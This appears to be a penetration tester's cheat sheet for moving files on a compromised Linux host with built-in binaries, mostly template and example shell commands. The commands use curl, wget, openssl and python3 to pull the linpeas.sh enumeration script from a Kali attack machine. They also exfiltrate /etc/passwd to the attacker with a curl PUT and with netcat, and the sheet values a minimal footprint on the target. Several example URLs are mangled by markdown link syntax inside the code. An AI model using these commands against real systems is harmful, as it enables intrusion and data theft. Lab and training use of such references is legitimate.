## Linux File Transfers (GTFOBins — Built-in Binaries)

### Quick Placeholder Guide

* `<KALI_IP>`: IP address of your Kali attack machine (e.g., `10.10.17.197`).
* `<HTTP_PORT>`: Port where your Kali HTTP server is listening (e.g., `8000`).
* `<UPLOAD_PORT>`: Port where your Kali Nginx/upload server is listening (e.g., `9001`).
* `<TLS_PORT>`: Port for encrypted `openssl` file transfer (e.g., `8443`).
* `<NC_PORT>`: Port for Netcat raw TCP transfer (e.g., `4444`).
* `<REMOTE_FILE>`: Name of the file hosted on your Kali server (e.g., `linpeas.sh`).
* `<DEST_PATH>`: Full destination path on the Linux target (e.g., `/tmp/linpeas.sh`).
* `<LOCAL_FILE>`: Full path of the file on the Linux target you want to exfiltrate (e.g., `/etc/passwd`).
* `<URL_PATH>`: Upload endpoint folder path on Kali (e.g., `/SecretUploadDirectory/`).
* `<DEST_FILENAME>`: Filename to save as on your Kali server (e.g., `users.txt`).

---

### Theory: What is GTFOBins?

* **Core Concept:** **GTFOBins** (`gtfobins.github.io`) is a curated list of native Unix/Linux binaries that can be used to transfer files, bypass local restrictions, or escalate privileges without installing extra tools.

* **Why Use Built-in Linux Binaries?**
  * **Minimal Footprint:** Avoids installing third-party packages on a compromised Linux host.
  * **Flexible Fallbacks:** If `curl` or `wget` is missing on a hardened server, built-in utilities like `python3`, `openssl`, or `nc` can still move files reliably.

---

### 1. `curl` & `wget` (Standard HTTP Download & Upload)

**Download with `curl` — Template:**

```bash
curl http://<KALI_IP>:<HTTP_PORT>/<REMOTE_FILE> -o <DEST_PATH>
```

**Download with `curl` — Example:**

```bash
curl [http://10.10.17.197:8000/linpeas.sh](http://10.10.17.197:8000/linpeas.sh) -o /tmp/linpeas.sh
```

**Download with `wget` — Template:**

```bash
wget http://<KALI_IP>:<HTTP_PORT>/<REMOTE_FILE> -O <DEST_PATH>
```

**Download with `wget` — Example:**

```bash
wget [http://10.10.17.197:8000/linpeas.sh](http://10.10.17.197:8000/linpeas.sh) -O /tmp/linpeas.sh
```

**Upload with `curl` (`PUT` Request) — Template:**

```bash
curl -T <LOCAL_FILE> http://<KALI_IP>:<UPLOAD_PORT><URL_PATH><DEST_FILENAME>
```

**Upload with `curl` (`PUT` Request) — Example:**

```bash
curl -T /etc/passwd [http://10.10.17.197:9001/SecretUploadDirectory/users.txt](http://10.10.17.197:9001/SecretUploadDirectory/users.txt)
```

---

### 2. `openssl` (Encrypted File Transfer without `curl` or `wget`)

Transfers files over an encrypted TLS connection when standard HTTP downloaders are unavailable.

**Step 1: Generate a self-signed certificate on Kali:**

```bash
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes
```

**Step 2: Serve the file on Kali — Template:**

```bash
openssl s_server -quiet -accept <TLS_PORT> -cert cert.pem -key key.pem < <REMOTE_FILE>
```

**Step 2: Serve the file on Kali — Example:**

```bash
openssl s_server -quiet -accept 8443 -cert cert.pem -key key.pem < linpeas.sh
```

**Step 3: Receive the file on the Linux Target — Template:**

```bash
openssl s_client -connect <KALI_IP>:<TLS_PORT> -quiet > <DEST_PATH>
```

**Step 3: Receive the file on the Linux Target — Example:**

```bash
openssl s_client -connect 10.10.17.197:8443 -quiet > /tmp/linpeas.sh
```

---

### 3. `python3` (Download File without `curl` or `wget`)

Uses Python's built-in `urllib.request` module to pull a file over HTTP.

**Template:**

```bash
python3 -c 'import urllib.request; urllib.request.urlretrieve("http://<KALI_IP>:<HTTP_PORT>/<REMOTE_FILE>", "<DEST_PATH>")'
```

**Example:**

```bash
python3 -c 'import urllib.request; urllib.request.urlretrieve("[http://10.10.17.197:8000/linpeas.sh](http://10.10.17.197:8000/linpeas.sh)", "/tmp/linpeas.sh")'
```

---

### 4. `nc` / Netcat (Raw TCP File Transfer)

**Step 1: Start listener on Kali to receive the file — Template:**

```bash
nc -lvnp <NC_PORT> > <DEST_FILENAME>
```

**Step 1: Start listener on Kali — Example:**

```bash
nc -lvnp 4444 > users.txt
```

**Step 2: Send file from the Linux Target — Template:**

```bash
nc -w 3 <KALI_IP> <NC_PORT> < <LOCAL_FILE>
```

**Step 2: Send file from the Linux Target — Example:**

```bash
nc -w 3 10.10.17.197 4444 < /etc/passwd
```
